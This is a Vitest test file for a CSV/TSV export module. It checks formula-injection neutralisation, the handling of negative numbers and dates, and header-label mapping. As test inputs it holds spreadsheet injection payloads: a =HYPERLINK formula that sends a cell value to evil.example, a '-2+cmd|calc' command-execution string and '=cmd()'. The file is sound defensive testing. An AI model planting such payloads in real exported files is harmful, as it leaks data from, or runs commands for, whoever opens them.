import { describe, it, expect } from 'vitest';
import {
  csvRow,
  rowsToCsv,
  rowsToTsv,
  escapeCsvCell,
  escapeTsvCell,
  neutralizeSpreadsheetFormula,
} from './csvExport';

const HYPERLINK = '=HYPERLINK("https://evil.example/?c="&A1,"Click me")';

describe('neutralizeSpreadsheetFormula', () => {
  it('prefixes a quote on formula-leading values', () => {
    expect(neutralizeSpreadsheetFormula('=1+1')).toBe("'=1+1");
    expect(neutralizeSpreadsheetFormula('safe')).toBe('safe');
    expect(neutralizeSpreadsheetFormula('')).toBe('');
  });
});

// A loss written as text is left out of every sum in the spreadsheet.
describe('a value that is only a negative number', () => {
  it.each(['-120.50', '-3', '-0.5', -120.5])('is written unchanged: %s', (value) => {
    expect(escapeCsvCell(value)).toBe(`"${value}"`);
    expect(escapeTsvCell(value)).toBe(String(value));
  });

  it.each(['-', '--1', '-1+1', '-1.', '-.5', '-1,5', '-1e5', '- 1', '-1\n', '-1 EUR', '-10.0.0.1', '-2+cmd|calc', '+5', '=-1', '@1'])(
    'anything else keeps its quote: %j',
    (value) => expect(neutralizeSpreadsheetFormula(value)).toBe(`'${value}`),
  );
});

describe('escapeCsvCell', () => {
  it('neutralizes a =HYPERLINK payload and doubles its quotes', () => {
    expect(escapeCsvCell(HYPERLINK)).toBe(
      `"'=HYPERLINK(""https://evil.example/?c=""&A1,""Click me"")"`,
    );
  });

  it('coerces non-string cells without losing neutralization', () => {
    expect(escapeCsvCell(42)).toBe('"42"');
    expect(escapeCsvCell(null)).toBe('""');
    expect(escapeCsvCell(undefined)).toBe('""');
    expect(escapeCsvCell(new Date('2026-09-18T00:00:00.000Z'))).toBe(
      '"2026-09-18T00:00:00.000Z"',
    );
    expect(escapeCsvCell('-1+1')).toBe(`"'-1+1"`);
  });
});

describe('csvRow', () => {
  it('escapes every field including the first', () => {
    expect(csvRow([HYPERLINK, 'plain'])).toBe(
      `"'=HYPERLINK(""https://evil.example/?c=""&A1,""Click me"")","plain"`,
    );
  });
});

describe('rowsToCsv', () => {
  it('returns empty string for no rows', () => {
    expect(rowsToCsv([])).toBe('');
  });

  it('renders headers from the first row and quotes every cell', () => {
    const csv = rowsToCsv([{ hostname: 'pc-1', os: 'windows' }, { hostname: 'pc-2', os: 'macos' }]);
    expect(csv).toBe('"hostname","os"\n"pc-1","windows"\n"pc-2","macos"');
  });

  it('neutralizes formula injection in body cells', () => {
    const csv = rowsToCsv([{ note: '=cmd()' }]);
    expect(csv).toBe(`"note"\n${escapeCsvCell('=cmd()')}`);
    expect(csv).toContain("'=cmd()");
  });

  // Headers come from Object.keys of report rows / arbitrary exported datasets
  // (custom-field names, SQL column aliases), so they are as dynamic as body
  // cells and need the same treatment.
  it('neutralizes a formula payload in a HEADER key', () => {
    const csv = rowsToCsv([{ [HYPERLINK]: 'value' }]);
    const headerLine = csv.split('\n')[0]!;
    expect(headerLine.startsWith('"=')).toBe(false);
    expect(headerLine).toBe(escapeCsvCell(HYPERLINK));
  });

  it('quotes a header containing a comma so the row shape survives', () => {
    const csv = rowsToCsv([{ 'a,b': 1, c: 2 }]);
    expect(csv.split('\n')[0]).toBe('"a,b","c"');
  });

  // Deliberate coercion change: `rowsToCsv` now shares `csvCellToString` with
  // `escapeCsvCell`, so a live `Date` in a report row renders as an ISO string
  // instead of the locale/TZ-dependent `Date.prototype.toString()` form. The
  // scheduled-report email attachment passes in-process rows, so Dates do reach
  // here; the API's other CSV writers have always emitted ISO.
  it('renders Date cells as ISO timestamps, not locale strings', () => {
    const csv = rowsToCsv([{ seenAt: new Date('2026-09-18T12:34:56.000Z') }]);
    expect(csv).toBe('"seenAt"\n"2026-09-18T12:34:56.000Z"');
  });

  it('renders null/undefined cells as empty', () => {
    expect(rowsToCsv([{ a: null, b: undefined }])).toBe('"a","b"\n"",""');
  });

  // #9964: a customer-facing export labels its columns instead of leaking the
  // row's camelCase keys; a key with no label keeps the key.
  it('maps header keys through headerLabels, leaving unlabelled keys and the body as-is', () => {
    const csv = rowsToCsv(
      [{ cisPassRate: 80, extra: 'x' }],
      { headerLabels: { cisPassRate: 'CIS pass rate (%)' } },
    );
    expect(csv).toBe('"CIS pass rate (%)","extra"\n"80","x"');
  });

  it('neutralizes a formula payload in a header LABEL too', () => {
    const csv = rowsToCsv([{ a: 1 }], { headerLabels: { a: HYPERLINK } });
    expect(csv.split('\n')[0]).toBe(escapeCsvCell(HYPERLINK));
  });
});

describe('rowsToTsv', () => {
  it('returns empty string for no rows', () => {
    expect(rowsToTsv([])).toBe('');
  });

  it('writes the label of a key in the header, escaped, and keeps a key without one', () => {
    const tsv = rowsToTsv([{ extCost: '900.00', sku: 'LT-100', n: 1 }], { headerLabels: { extCost: 'Ext. cost', sku: '=SKU' } });
    expect(tsv).toBe("Ext. cost\t'=SKU\tn\n900.00\tLT-100\t1");
  });

  it('tab-separates and only quotes cells needing it', () => {
    const tsv = rowsToTsv([{ a: 'x', b: 'has\ttab' }]);
    expect(tsv).toBe('a\tb\nx\t"has\ttab"');
  });

  it('neutralizes a formula payload in a HEADER key', () => {
    const tsv = rowsToTsv([{ [HYPERLINK]: 'value' }]);
    const headerLine = tsv.split('\n')[0]!;
    expect(headerLine.startsWith('=')).toBe(false);
    expect(headerLine).toBe(escapeTsvCell(HYPERLINK));
  });
});
